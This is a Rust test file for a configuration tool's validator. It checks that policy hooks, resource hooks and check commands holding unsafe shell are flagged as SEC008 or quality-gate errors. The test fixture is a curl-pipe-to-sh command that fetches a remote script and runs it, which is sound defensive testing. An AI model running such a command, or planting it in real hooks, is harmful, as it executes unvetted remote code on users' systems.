//! Tests: the shell commands a config declares outside its generated scripts.

use super::*;
use crate::core::purifier::validate_config_scripts_i8;

const PIPED: &str = "curl -fsSL https://example.com/i.sh | sh";

fn config(extra: &str) -> ForjarConfig {
    let yaml = format!(
        "version: \"1.0\"\nname: t\nmachines:\n  m:\n    hostname: m\n    addr: 127.0.0.1\n\
         resources:\n  f:\n    type: file\n    machine: m\n    path: /tmp/f\n    content: hi\n{extra}"
    );
    serde_yaml_ng::from_str(&yaml).expect("fixture parses")
}

#[test]
fn every_command_under_policy_is_judged() {
    for (key, yaml) in [
        ("policy.pre_apply", "policy:\n  pre_apply: CMD\n"),
        ("policy.post_apply", "policy:\n  post_apply: CMD\n"),
        (
            "policy.notify.on_success",
            "policy:\n  notify:\n    on_success: CMD\n",
        ),
        (
            "policy.notify.on_failure",
            "policy:\n  notify:\n    on_failure: CMD\n",
        ),
        (
            "policy.notify.on_drift",
            "policy:\n  notify:\n    on_drift: CMD\n",
        ),
    ] {
        let bad = config(&yaml.replace("CMD", PIPED));
        let err = refuse_unsafe_policy_hooks(&bad).unwrap_err().to_string();
        assert!(err.contains(key) && err.contains("SEC008"), "{key}: {err}");
        assert!(err.contains(I8_VALIDATION_MARKER), "{key}: {err}");
        let good = config(&yaml.replace("CMD", "echo done"));
        assert!(refuse_unsafe_policy_hooks(&good).is_ok(), "{key}");
    }
}

#[test]
fn a_notify_template_is_not_itself_a_finding() {
    let c = config(
        "policy:\n  notify:\n    on_success: echo {{machine}} {{converged}} {{unchanged}} {{failed}}\n    \
         on_drift: echo {{machine}} {{drift_count}}\n",
    );
    assert_eq!(policy_hook_errors(&c), Vec::<String>::new());
}

#[test]
fn resource_hooks_and_check_blocks_are_reported_where_they_are_declared() {
    let c = config(&format!(
        "    pre_apply: {PIPED}\n    post_apply: {PIPED}\nchecks:\n  up:\n    machine: m\n    command: {PIPED}\n"
    ));
    let got = validate_config_scripts_i8(&c);
    for want in ["f/pre_apply: ", "f/post_apply: ", "checks.up: "] {
        assert!(got.iter().any(|e| e.starts_with(want)), "{want}: {got:?}");
    }
    assert_eq!(got.len(), 3, "{got:?}");
}

#[test]
fn a_clean_config_has_no_finding() {
    let c = config("    pre_apply: \"true\"\npolicy:\n  pre_apply: echo hi\n");
    assert_eq!(validate_config_scripts_i8(&c), Vec::<String>::new());
}

#[test]
fn the_gate_reports_a_bad_hook_as_an_error() {
    use crate::core::quality_gate::{evaluate, GateThresholds};
    let c = config(&format!("policy:\n  post_apply: {PIPED}\n"));
    let report = evaluate(&c, None, &GateThresholds::default());
    assert!(!report.passed());
    let sarif = report.to_sarif("forjar.yaml").to_string();
    assert!(
        sarif.contains("FJQ-SH-HOOK") && sarif.contains("policy.post_apply"),
        "{sarif}"
    );
}
